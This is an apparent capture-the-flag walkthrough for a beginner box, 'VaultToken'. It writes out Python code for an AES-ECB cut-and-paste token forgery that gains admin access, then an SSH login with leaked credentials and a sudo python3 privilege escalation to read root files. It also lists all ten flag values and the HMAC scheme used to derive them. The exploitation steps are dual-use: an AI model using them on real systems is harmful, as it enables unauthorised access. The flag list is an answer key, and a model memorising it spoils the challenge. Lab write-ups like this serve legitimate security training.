# Ironveil Systems -- VaultToken: live-platform walkthrough

Verified 2026-12-17 against a real instance provisioned through
`ctf-orchestrator`'s own `/instances` API (docker backend), with a
throwaway `team_secret`. No bugs found -- every one of the 10 flags
works end to end over the real network, including the genuine AES-ECB
cut-and-paste forgery (no key recovery needed).

## Verified chain

```
docker build -t ctf-boxes/ironveil-beginner-vaulttoken:latest -f docker/Dockerfile .
docker run -d -e CTF_SECRET=<team_secret> -p 7422:7422 -p 22:22 ctf-boxes/ironveil-beginner-vaulttoken:latest
```

Connect and register two accounts to harvest their 16-byte AES-ECB
token blocks:
```python
import socket
s = socket.create_connection((host, 7422))
s.recv(4096)                             # banner: Flag 1, HLC{93e8287459}

s.sendall(b"REGISTER admin\n")
admin_token = s.recv(4096).decode().split("token: ")[1].strip()
admin_block = admin_token[:32]           # first AES block (hex) = encrypted "admin"-containing block

s.sendall(b"STATUS\n")                   # Flag 3, HLC{606617f943}

s.sendall(b"REGISTER wrencast\n")
my_token = s.recv(4096).decode().split("token: ")[1].strip()
my_username_block = my_token[:32]        # same cipher, our own first block

s.sendall(f"WHOAMI {my_token}\n".encode())   # Flag 4, HLC{d0c35fabfd}

forged = my_username_block + admin_block    # cut-and-paste: our block + admin's block
s.sendall(f"ADMIN {forged}\n".encode())
# -> ACCESS GRANTED, leaks svc_vaulttoken / Vault-Vouch-3!, Flag 5, HLC{63e2ef0209}
```

**Flag 2** -- `strings` on the stripped binary, via the leaked SSH
credential:
```
ssh svc_vaulttoken@<host>   # password: Vault-Vouch-3!
strings /opt/vaulttokend | grep HLC   # -> HLC{e07e59dd0c}
```

**Flags 6, 7** -- plain files in the service account's home:
```
cat user.txt    # HLC{e6ead573df}
cat notes.txt   # states Flag 7 directly: HLC{259c62e5f4}
                # also discloses: passwordless sudo on /usr/bin/python3
```

**Flags 8, 9, 10** -- GTFOBins `python3` privilege escalation to root:
```
sudo python3 -c 'print(open("/var/log/vaulttoken_ops.log").read())'   # HLC{a0697cd60c}
sudo python3 -c 'import os; os.system("cat /root/audit_notes.txt /root/root.txt")'
# -> HLC{5634402b97}, HLC{1493a20f0c}
```

All 10 values were cross-checked against
`HMAC-SHA256(team_secret, f"{box_id}:{n}").hexdigest()[:10]` computed
independently in Python -- exact match for every flag, confirming
these validate correctly against the real platform's
`ctf-platform/app/flags.py:expected_flag()`.
